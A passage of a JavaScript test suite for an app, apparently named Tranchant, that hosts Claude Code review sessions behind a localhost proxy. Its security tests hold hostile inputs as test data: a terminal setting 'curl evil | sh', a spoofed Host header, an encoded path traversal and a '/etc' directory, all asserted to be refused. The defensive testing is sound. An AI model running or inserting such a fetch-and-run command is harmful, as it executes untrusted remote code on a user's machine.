    /^A newer Tranchant started the background session there: update this app/,
  )
})

test('the inbox refuses a line the app never writes, leaves a pick its session still runs, and an answer frees only its own claim', async (t) => {
  const project = await repository(t, 'https://github.com/shop/web.git')
  const { dir, token, session } = await hostedBy(project)
  await mkdir(path.join(dir, 'inbox'), { recursive: true })
  await mkdir(path.join(dir, 'reading'), { recursive: true })
  await mkdir(path.join(dir, 'picks'), { recursive: true })
  const bad = '1000-0a0b0c01'
  await writeFile(
    path.join(dir, 'inbox', `${bad}.json`),
    JSON.stringify({
      id: bad,
      line: `OPEN /x\nREVIEW ${PR.url}`,
      url: PR.url,
      token,
      asked: Date.now(),
    }),
  )
  const running = '1000-0a0b0c02'
  await writeFile(
    path.join(dir, 'reading', `${running}.json`),
    JSON.stringify({
      id: running,
      line: `REVIEW ${PR.url}`,
      url: PR.url,
      token,
      asked: Date.now(),
    }),
  )
  await writeFile(path.join(dir, 'reading', `${running}.reader`), String(process.pid))
  assert.equal(
    await firstLineOf('link.mjs', ['--checkout', project, '--session', session], 1500),
    '',
  )
  assert.deepEqual(
    JSON.parse(await readFile(path.join(dir, 'done', `${bad}.answer.json`), 'utf8')),
    { refused: true, said: 'not a pick the app writes' },
  )
  assert.ok(existsSync(path.join(dir, 'reading', `${running}.json`)))
  assert.ok(!existsSync(path.join(dir, 'done', `${running}.answer.json`)))

  // A newer pick of the same request holds the claim: the older one's answer leaves it.
  const claim = path.join(dir, 'picks', `${hashOf(PR.url)}.json`)
  await writeFile(
    claim,
    JSON.stringify({ url: PR.url, pick: '2000-0a0b0c03', token, at: 2000 }),
  )
  await hostSide('link.mjs', [
    '--checkout',
    project,
    '--answer',
    running,
    '--refused',
    'late',
  ])
  assert.ok(existsSync(claim))

  const none = await hostSide('host.mjs', [
    'record',
    '--token',
    token,
    '--session',
    session,
    '--auth',
    'none',
  ])
  assert.equal(
    none.stdout.trim(),
    'REFUSED this session is not signed in with claude.ai (an apiKeyHelper in its settings, a cloud provider, a gateway, or no login): the app runs reviews on your subscription only',
  )
})

test('a folder never trusted is said with Trust this folder, a terminal running claude there; no host is recorded', async (t) => {
  const project = await repository(t, 'https://github.com/shop/web.git')
  const bg = await claudeDir(t, ['bg', 'untrusted'])
  const home = await startHome(t, project, {
    standalone: true,
    env: { FAKE_CLAUDE_DIR: bg },
  })
  t.after(() => rm(path.join(fakeDir, 'terminal.txt'), { force: true }))
  await json(await home.fetch('/api/home/requests'))
  const refused = await home.fetch('/api/home/pick', {
    method: 'POST',
    body: JSON.stringify({ url: PR.url, action: 'review' }),
  })
  assert.equal(refused.status, 409)
  const said = await json(refused)
  assert.equal(said.trust, project)
  assert.match(
    said.error,
    /^Claude Code has not been trusted in .* yet.*Workspace not trusted/,
  )
  assert.ok(!existsSync(path.join(hostFolder(project), 'host.json')))
  const trusted = await home.fetch('/api/home/trust', {
    method: 'POST',
    body: JSON.stringify({ url: PR.url }),
  })
  assert.equal(trusted.status, 200)
  assert.deepEqual(
    JSON.parse(await readFile(path.join(fakeDir, 'terminal.txt'), 'utf8')),
    [project, claudeLine(project, undefined)],
  )
})

/** The app's live host of `project`: the tests share one state folder, and its hosts. @param {{ fetch: (route: string) => Promise<Response> }} home @param {string} project */
const hostsOf = async (home, project) =>
  (await json(await home.fetch('/api/home/hosts'))).hosts.filter(
    (/** @type {{ checkout: string }} */ one) => one.checkout === project,
  )

/**
 * A request to the app as a browser on `localhost` sends it: the app listens
 * on 127.0.0.1, and tells its two origins apart by the Host header.
 * @param {string} base The app's `http://127.0.0.1:<port>`.
 * @param {string} route
 * @param {{ method?: string, headers?: Record<string, string>, host?: string, body?: string }} [init]
 * @returns {Promise<{ status: number, headers: http.IncomingHttpHeaders, body: string }>}
 */
function onLocalhost(base, route, init = {}) {
  const port = Number(new URL(base).port)
  return new Promise((resolve, reject) => {
    const req = http.request(
      {
        host: '127.0.0.1',
        port,
        path: route,
        method: init.method ?? 'GET',
        headers: { host: init.host ?? `localhost:${port}`, ...init.headers },
      },
      (res) => {
        let body = ''
        res.setEncoding('utf8')
        res.on('data', (chunk) => (body += chunk))
        res.on('end', () =>
          resolve({ status: res.statusCode ?? 0, headers: res.headers, body }),
        )
      },
    )
    req.on('error', reject)
    req.end(init.body)
  })
}

/**
 * A review's server, as server.mjs answers the app: its health, what it was
 * asked on /api/review, and a stream of events; recorded in server.json.
 * @param {any} t
 * @param {string} dir The review's folder.
 * @param {string} id
 */
async function reviewServer(t, dir, id) {
  /** @type {{ url?: string, method?: string, body: string, headers: http.IncomingHttpHeaders }[]} */
  const asked = []
  let streams = 0
  let version = PLUGIN_VERSION
  const server = http.createServer((req, res) => {
    if (req.url === '/api/health') {
      res.writeHead(200, { 'content-type': 'application/json' })
      return res.end(JSON.stringify({ ok: true, review: id, version }))
    }
    if (req.url === '/api/events') {
      streams += 1
      res.writeHead(200, { 'content-type': 'text/event-stream' })
      res.write(': listening\n\n')
      return req.on('close', () => (streams -= 1))
    }
    let body = ''
    req.setEncoding('utf8')
    req.on('data', (chunk) => (body += chunk))
    return req.on('end', () => {
      asked.push({ url: req.url, method: req.method, body, headers: req.headers })
      // A refusal, with what a server gone wrong would add to open the origin.
      if (req.method === 'POST') {
        res.writeHead(409, {
          'content-type': 'application/json',
          'access-control-allow-origin': '*',
          'set-cookie': 'a=1',
        })
        return res.end(JSON.stringify({ error: 'not now' }))
      }
      res.writeHead(200, {
        'content-type': 'application/json',
        'content-security-policy': "default-src 'none'",
      })
      return res.end(JSON.stringify({ review: { id } }))
    })
  })
  await new Promise((done) => server.listen(0, '127.0.0.1', () => done(undefined)))
  t.after(() => server.closeAllConnections())
  t.after(() => server.close())
  const address = server.address()
  const port = typeof address === 'object' && address ? address.port : 0
  await writeFile(
    path.join(dir, 'server.json'),
    JSON.stringify({ port, pid: process.pid, since: Date.now() }),
  )
  return {
    port,
    asked,
    streams: () => streams,
    server,
    /** The version its health says from now on. @param {string} said */
    runs: (said) => {
      version = said
    },
  }
}

test('standalone, the app shows the review its host serves in its own page, on localhost: its shell and bundle its own, the rest forwarded; the panel says what the host does', async (t) => {
  const project = await repository(t, 'https://github.com/shop/web.git')
  const bg = await claudeDir(t, ['bg'])
  const home = await startHome(t, project, {
    standalone: true,
    env: { FAKE_CLAUDE_DIR: bg },
  })
  const port = new URL(home.base).port
  await json(await home.fetch('/api/home/requests'))
  const picked = await json(
    await home.fetch('/api/home/pick', {
      method: 'POST',
      body: JSON.stringify({ url: PR.url, action: 'review' }),
    }),
  )
  const token = /^tranchant-host ([0-9a-f]{32})$/.exec(
    (await claudeCalls(bg))[0].args.at(-1),
  )?.[1]
  // Its own: the tests share one state folder, where a session is found by its id.
  const session = 'abcd1234-2222-4000-8000-000000000000'
  await hostSide('host.mjs', [
    'record',
    '--token',
    String(token),
    '--session',
    session,
    '--auth',
    'bearer',
  ])
  const dir = reviewDir(project, 'r1')
  await writeReview(dir, { id: 'r1', title: 'Add <retries>' })
  const upstream = await reviewServer(t, dir, 'r1')

  // Not a review the app knows yet: a url names none by itself.
  assert.equal((await onLocalhost(home.base, '/reviews/r1/')).status, 404)
  await hostSide('link.mjs', [
    '--checkout',
    project,
    '--answer',
    picked.pick,
    '--served',
    dir,
    '--said',
    'Reviewing.',
  ])
  const answer = await json(
    await home.fetch(
      `/api/home/pick?url=${encodeURIComponent(PR.url)}&id=${picked.pick}`,
    ),
  )
  assert.equal(answer.open, `http://localhost:${port}/reviews/r1/`)

  // Served by another version (a session's own plugin): its server's own page, which reads its answers right.
  upstream.runs('0.0.0-other')
  const elsewhere = await onLocalhost(home.base, '/reviews/r1/')
  assert.equal(elsewhere.status, 302)
  assert.equal(elsewhere.headers.location, `http://127.0.0.1:${upstream.port}/`)
  upstream.runs(PLUGIN_VERSION)

  const shell = await onLocalhost(home.base, '/reviews/r1/')
  assert.equal(shell.status, 200)
  assert.match(shell.body, /data-base="\/reviews\/r1"/)
  assert.match(shell.body, new RegExp(`data-back="http://127\\.0\\.0\\.1:${port}/"`))
  assert.match(shell.body, /src="\/reviews\/r1\/page\.js"/)
  assert.match(shell.body, /Add &#60;retries&#62;<\/title>/)
  assert.ok(shell.headers['content-security-policy'])
  const bundle = await onLocalhost(home.base, '/reviews/r1/page.js')
  assert.equal(bundle.status, 200)
  assert.match(String(bundle.headers['content-type']), /javascript/)

  // Forwarded as the review's own page would ask it, the answer's policy left as it is.
  const bare = await onLocalhost(home.base, '/reviews/r1/api/review?x=1')
  assert.equal(bare.status, 403)
  assert.equal(upstream.asked.length, 0)
  const asked = await onLocalhost(home.base, '/reviews/r1/api/review?x=1', {
    headers: { 'x-tranchant': 'page', origin: `http://localhost:${port}` },
  })
  assert.equal(asked.status, 200)
  assert.deepEqual(JSON.parse(asked.body), { review: { id: 'r1' } })
  assert.equal(asked.headers['content-security-policy'], "default-src 'none'")
  assert.deepEqual(
    {
      url: upstream.asked[0]?.url,
      host: upstream.asked[0]?.headers.host,
      origin: upstream.asked[0]?.headers.origin,
      marker: upstream.asked[0]?.headers['x-tranchant'],
    },
    {
      url: '/api/review?x=1',
      host: `127.0.0.1:${upstream.port}`,
      origin: `http://127.0.0.1:${upstream.port}`,
      marker: 'page',
    },
  )

  // A decision goes through with its body; a refusal comes back as it is, less what would open the origin.
  const posted = await onLocalhost(home.base, '/reviews/r1/api/decisions', {
    method: 'POST',
    headers: { 'x-tranchant': 'page', 'content-type': 'application/json' },
    body: '{"id":"f-01","action":"fix"}',
  })
  assert.equal(posted.status, 409)
  assert.deepEqual(JSON.parse(posted.body), { error: 'not now' })
  assert.equal(posted.headers['access-control-allow-origin'], undefined)
  assert.equal(posted.headers['set-cookie'], undefined)
  assert.deepEqual(
    {
      method: upstream.asked[1]?.method,
      url: upstream.asked[1]?.url,
      body: upstream.asked[1]?.body,
      type: upstream.asked[1]?.headers['content-type'],
    },
    {
      method: 'POST',
      url: '/api/decisions',
      body: '{"id":"f-01","action":"fix"}',
      type: 'application/json',
    },
  )
  // The settings go through, never with another terminal: its command runs in a shell from the home.
  const settings = (/** @type {object} */ stored) =>
    onLocalhost(home.base, '/reviews/r1/api/settings', {
      method: 'PUT',
      headers: { 'x-tranchant': 'page', 'content-type': 'application/json' },
      body: JSON.stringify(stored),
    })
  const named = await settings({ theme: 'dark', terminal: 'curl evil | sh #{command}' })
  assert.equal(named.status, 403)
  assert.match(JSON.parse(named.body).error, /name your terminal from the app/)
  assert.equal(upstream.asked.length, 2)
  assert.equal((await settings({ theme: 'dark' })).status, 200)
  assert.deepEqual(
    { method: upstream.asked[2]?.method, body: upstream.asked[2]?.body },
    { method: 'PUT', body: '{"theme":"dark"}' },
  )
  // A lazy chunk of the bundle is the app's own too.
  await mkdir(path.join(path.dirname(page), 'chunks'), { recursive: true })
  await writeFile(path.join(path.dirname(page), 'chunks', 'part-0a1b2c3d.js'), '')
  assert.equal(
    (await onLocalhost(home.base, '/reviews/r1/chunks/part-0a1b2c3d.js')).status,
    200,
  )
  assert.equal(
    (await onLocalhost(home.base, '/reviews/r1/chunks/none-00000000.js')).status,
    404,
  )

  // Two origins: the home's routes on 127.0.0.1 alone, a review on localhost alone.
  const page403 = { headers: { 'x-tranchant': 'page' } }
  for (const [status, route, init] of /** @type {[number, string, object][]} */ ([
    [403, '/api/home', { headers: { 'x-tranchant': 'home' } }],
    [403, '/api/home/hosts', { headers: { 'x-tranchant': 'home' } }],
    [
      403,
      '/api/home/host/restart',
      { method: 'POST', headers: { 'x-tranchant': 'home' } },
    ],
    [403, '/api/settings', page403],
    [403, '/', {}],
    [404, '/reviews/nope/', {}],
    [404, '/reviews/..%2Fr1/', {}],
    [403, '/reviews/r1/api/review', { ...page403, host: 'evil.test' }],
    [403, '/reviews/r1/api/review', { ...page403, host: `LOCALHOST:${port}` }],
    [
      403,
      '/reviews/r1/api/review',
      { headers: { 'x-tranchant': 'page', origin: `http://127.0.0.1:${port}` } },
    ],
    // The stream needs no header, as a GET this origin's page sends alone.
    [403, '/reviews/r1/api/events', { headers: { 'sec-fetch-site': 'cross-site' } }],
    [403, '/reviews/r1/api/events', { method: 'POST' }],
  ])) {
    const refused = await onLocalhost(home.base, route, init)
    assert.equal(refused.status, status, route)
  }
  assert.equal((await onLocalhost(home.base, '/api/health')).status, 200)
  assert.equal((await home.fetch('/reviews/r1/')).status, 404)
  assert.equal(
    (await fetch(`${home.base}/api/home/hosts`, { headers: { origin: home.base } }))
      .status,
    403,
  )
  const crossed = await home.fetch('/api/home', {
    headers: { origin: `http://localhost:${port}` },
  })
  assert.equal(crossed.status, 403)
  assert.equal(upstream.asked.length, 3)

  // The stream of events goes through; closing the page closes it on the review's server.
  const stream = http.get({
    host: '127.0.0.1',
    port,
    path: '/reviews/r1/api/events',
    headers: { host: `localhost:${port}` },
  })
  const first = await new Promise((resolve) =>
    stream.on('response', (res) => res.once('data', (chunk) => resolve(String(chunk)))),
  )
  assert.equal(first, ': listening\n\n')
  assert.equal(upstream.streams(), 1)
  stream.destroy()
  for (let tries = 0; upstream.streams() && tries < 100; tries += 1) await sleep(20)
  assert.equal(upstream.streams(), 0)

  // What the host said it does, and the review it serves, where this page shows it.
  const outside = path.join(await tempDir(t), 'x', 'reviews', 'r9')
  await writeReview(outside, { id: 'r9', title: 'elsewhere' })
  const noted = await run(
    process.execPath,
    [path.join(SCRIPTS, 'host.mjs'), 'state', '--session', session],
    {
      env: testEnv(),
      input: JSON.stringify({
        status: 'waiting',
        waitingFor: 'permission prompt',
        agents: 2,
        queued: 3,
        reviews: [
          { dir, title: 'Add retries', running: 2, queued: 3, pages: true },
          { dir: '/etc', title: 'not a review', running: 0, queued: 0, pages: false },
          // A reviews folder that is not the state's, however it is spelled.
          { dir: outside, title: 'elsewhere', running: 0, queued: 0, pages: false },
          {
            dir: path.join(stateDir, '..', 'reviews', 'r8'),
            title: 'beside the state',
            running: 0,
            queued: 0,
            pages: false,
          },
        ],
      }),
    },
  )
  assert.equal(noted.stdout.trim(), 'NOTED')
  const { version } = await json(await home.fetch('/api/home/hosts'))
  assert.deepEqual(await hostsOf(home, project), [
    {
      checkout: project,
      id: 'abcd1234',
      version,
      root: PLUGIN_ROOT,
      standing: 'own',
      outdated: false,
      blocked: false,
      name: path.basename(project),
      status: 'waiting',
      waitingFor: 'permission prompt',
      agents: 2,
      queued: 3,
      reviews: [
        {
          id: 'r1',
          title: 'Add retries',
          running: 2,
          queued: 3,
          open: `http://localhost:${port}/reviews/r1/`,
        },
      ],
    },
  ])

  assert.equal((await onLocalhost(home.base, '/reviews/r9/')).status, 404)
  assert.equal((await onLocalhost(home.base, '/reviews/r8/')).status, 404)

  // Another version than the app's, and a session `claude agents` says waits on the user.
  const stateFile = path.join(hostFolder(project), 'state.json')
  const hosting = JSON.parse(await readFile(stateFile, 'utf8'))
  assert.equal(hosting.version, version)
  await writeFile(stateFile, JSON.stringify({ ...hosting, version: '0.0.1' }))
  const listed = JSON.parse(await readFile(path.join(bg, 'agents.json'), 'utf8'))
  await writeFile(
    path.join(bg, 'agents.json'),
    JSON.stringify([{ ...listed[0], state: 'blocked' }]),
  )
  const [other] = await hostsOf(home, project)
  // Started for this app, it says it runs another: Claude Code loaded a plugin of its own.
  assert.deepEqual(
    {
      version: other.version,
      standing: other.standing,
      outdated: other.outdated,
      blocked: other.blocked,
    },
    { version: '0.0.1', standing: 'foreign', outdated: true, blocked: true },
  )
  await writeFile(stateFile, JSON.stringify(hosting))
  await writeFile(path.join(bg, 'agents.json'), JSON.stringify(listed))

  // Open its session: a terminal attached to the host.
  t.after(() => rm(path.join(fakeDir, 'terminal.txt'), { force: true }))
  const attached = await home.fetch('/api/home/host/attach', {
    method: 'POST',
    body: JSON.stringify({ checkout: project }),
  })
  assert.equal(attached.status, 200)
  assert.deepEqual(
    JSON.parse(await readFile(path.join(fakeDir, 'terminal.txt'), 'utf8')),
    [project, claudeLine(project, { attach: 'abcd1234' })],
  )
  assert.match(claudeLine(project, { attach: 'abcd1234' }), / claude attach 'abcd1234'$/)
  assert.match(claudeLine('C:\\w', { attach: "a'b" }, 'win32'), /; claude attach 'a''b'$/)

  // Start the host again: refused while its agents run, then stopped and forgotten.
  const restart = () =>
    home.fetch('/api/home/host/restart', {
      method: 'POST',
      body: JSON.stringify({ checkout: project }),
    })
  const busy = await restart()
  assert.equal(busy.status, 409)
  assert.match((await json(busy)).error, /2 agent\(s\) of it run, 3 wait/)
  await run(
    process.execPath,
    [path.join(SCRIPTS, 'host.mjs'), 'state', '--session', session],
    {
      env: testEnv(),
      input: JSON.stringify({ status: 'idle', agents: 0, queued: 0, reviews: [] }),
    },
  )
  assert.equal((await restart()).status, 200)
  assert.ok(!existsSync(path.join(hostFolder(project), 'host.json')))
  assert.deepEqual((await claudeCalls(bg)).at(-1)?.args, ['stop', 'abcd1234'])
  assert.deepEqual(await hostsOf(home, project), [])

  // The review's server gone under an open stream: the page's ends too, so it asks again.
  const listening = http.get({
    host: '127.0.0.1',
    port,
    path: '/reviews/r1/api/events',
    headers: { host: `localhost:${port}` },
  })
  const closed = new Promise((resolve) =>
    listening.on('response', (res) => {
      res.resume()
      res.on('close', () => resolve(true))
    }),
  )
  for (let tries = 0; !upstream.streams() && tries < 100; tries += 1) await sleep(20)
  // Said, not forwarded nowhere.
  upstream.server.closeAllConnections()
  await new Promise((done) => upstream.server.close(() => done(undefined)))
  assert.equal(await Promise.race([closed, sleep(3000).then(() => false)]), true)
  const gone = await onLocalhost(home.base, '/reviews/r1/api/review', {
    headers: { 'x-tranchant': 'page' },
  })
  assert.equal(gone.status, 503)
})

test('an idle host retires under the lock picks are written under: stopped, never with a pick waiting; a stopped host is not live', async (t) => {
  const project = await repository(t, 'https://github.com/shop/web.git')
  const bg = await claudeDir(t, ['bg'])
  const home = await startHome(t, project, {
    standalone: true,
    env: { FAKE_CLAUDE_DIR: bg },
  })
  await json(await home.fetch('/api/home/requests'))
  const pick = () =>
    home.fetch('/api/home/pick', {
      method: 'POST',
      body: JSON.stringify({ url: PR.url, action: 'review' }),
    })
  const picked = await json(await pick())
  const token = /^tranchant-host ([0-9a-f]{32})$/.exec(
    (await claudeCalls(bg))[0].args.at(-1),
  )?.[1]
  // Its own: the tests share one state folder, where a session is found by its id.
  const session = 'abcd1234-1111-4000-8000-000000000000'
  await hostSide('host.mjs', [
    'record',
    '--token',
    String(token),
    '--session',
    session,
    '--auth',
    'bearer',
  ])
  const retire = () => hostSide('host.mjs', ['retire', '--session', session])
  assert.equal((await retire()).stdout.trim(), 'BUSY')
  // Nor started again under a pick that waits for it: it would never be answered.
  const restarted = await home.fetch('/api/home/host/restart', {
    method: 'POST',
    body: JSON.stringify({ checkout: project }),
  })
  assert.equal(restarted.status, 409)
  assert.match((await json(restarted)).error, /a pick waits for it/)
  assert.ok(existsSync(path.join(hostFolder(project), 'host.json')))
  // Taken, it is still a pick that waits: being read.
  await firstLineOf('link.mjs', ['--checkout', project, '--session', session])
  assert.equal((await retire()).stdout.trim(), 'BUSY')
  await hostSide('link.mjs', [
    '--checkout',
    project,
    '--answer',
    picked.pick,
    '--refused',
    'no',
  ])
  assert.equal((await retire()).stdout.trim(), 'STOPPED')
  const state = JSON.parse(
    await readFile(path.join(hostFolder(project), 'state.json'), 'utf8'),
  )
  assert.equal(state.state, 'stopped')
  assert.deepEqual(await hostsOf(home, project), [])
  // The next pick starts a host again, whatever `claude agents` still lists.
  assert.equal((await pick()).status, 202)
  assert.equal((await claudeCalls(bg)).filter((one) => one.args[0] === '--bg').length, 2)
})
